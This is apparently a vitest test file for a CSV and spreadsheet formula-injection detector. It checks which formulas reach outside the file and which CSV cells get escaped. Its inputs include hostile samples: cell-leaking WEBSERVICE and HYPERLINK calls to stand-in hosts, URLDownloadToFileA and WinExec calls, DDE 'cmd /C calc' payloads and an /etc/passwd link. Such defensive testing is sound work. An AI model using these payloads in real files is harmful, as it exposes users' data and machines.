import { describe, expect, it } from 'vitest';
import { leavesTheFile, safeCsvText } from '../../src/index.js';

describe('a formula that leaves the file', () => {
  it.each([
    'WEBSERVICE("https://a.example/?q="&A1)',
    '_xlfn.WEBSERVICE("https://a.example")',
    '1+webservice (A1)',
    'RTD("prog",,"x")',
    'CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"http://a","b",0,0)',
    'REGISTER.ID("kernel32","WinExec")',
    '_xlfn.IMAGE("https://a.example/x.png")',
    'STOCKHISTORY("MSFT",TODAY())',
    '[Book2.xlsx]Sheet1!A1',
    "SUM('C:\\shared\\[Book2.xlsx]One'!A1:B2)",
    "'\\\\server\\share\\[x.xls]One'!A1",
    '[1]!Rate',
    'cmd|\' /C calc\'!A0',
    'DDE("cmd","/C calc","x")',
    'HYPERLINK("http://a.example","ok")',
    'HYPERLINK("file:///etc/passwd")',
    'HYPERLINK("https://a.example/?q="&A1)&HYPERLINK(A1)',
    'HYPERLINK(A1)',
    'HYPERLINK("https://a.example"&"@evil.example/")',
    'HYPERLINK("https://a.example/?q="&A1,"Total")',
    'HYPERLINK("https://a.example/" & A1)',
    'HYPERLINK("https://a.example/"^A1,"Total")',
    'IF(TRUE,HYPERLINK)',
  ])('is found: %s', (formula) => {
    expect(leavesTheFile(formula)).not.toBeNull();
    expect(leavesTheFile(`=${formula}`)).not.toBeNull();
  });

  it.each([
    'SUM(B2:B9)',
    "'My budget'!B2*1.1",
    'Jan!A1+SUM(Jan:Mar!B2)',
    'SUM(Table1[Amount])+Table1[[#This Row],[Price]]',
    '"WEBSERVICE(1)|[Book]Sheet!A1"',
    'HYPERLINK("https://a.example/report","Report")',
    'HYPERLINK("#Two!A1","Two")',
    'HYPERLINK( "https://a.example/report" , "To "&A1 )',
    'HYPERLINK("https://a.example/report")&A1',
    'IMAGES+CALLS',
    'IFERROR(VLOOKUP(A2,Rates!A:B,2,FALSE),0)',
  ])('is not found in %s', (formula) => {
    expect(leavesTheFile(formula)).toBeNull();
  });
});

describe('words in a CSV', () => {
  it.each(['=1+1', "=cmd|' /C calc'!A0", '+SUM(A1)', '-2+3', '@SUM(1)', '\t=1', ' =1', '\r=1', '\uff1d1+1'])('gets a mark so Excel runs nothing: %j', (text) => {
    expect(safeCsvText(text)).toBe(`'${text}`);
  });
  it.each(['-5', '+1.5', '-2.5e3', '-12%', 'a=1', '', '/etc/passwd', '5-3'])('stays as it is: %j', (text) => {
    expect(safeCsvText(text)).toBe(text);
  });
});
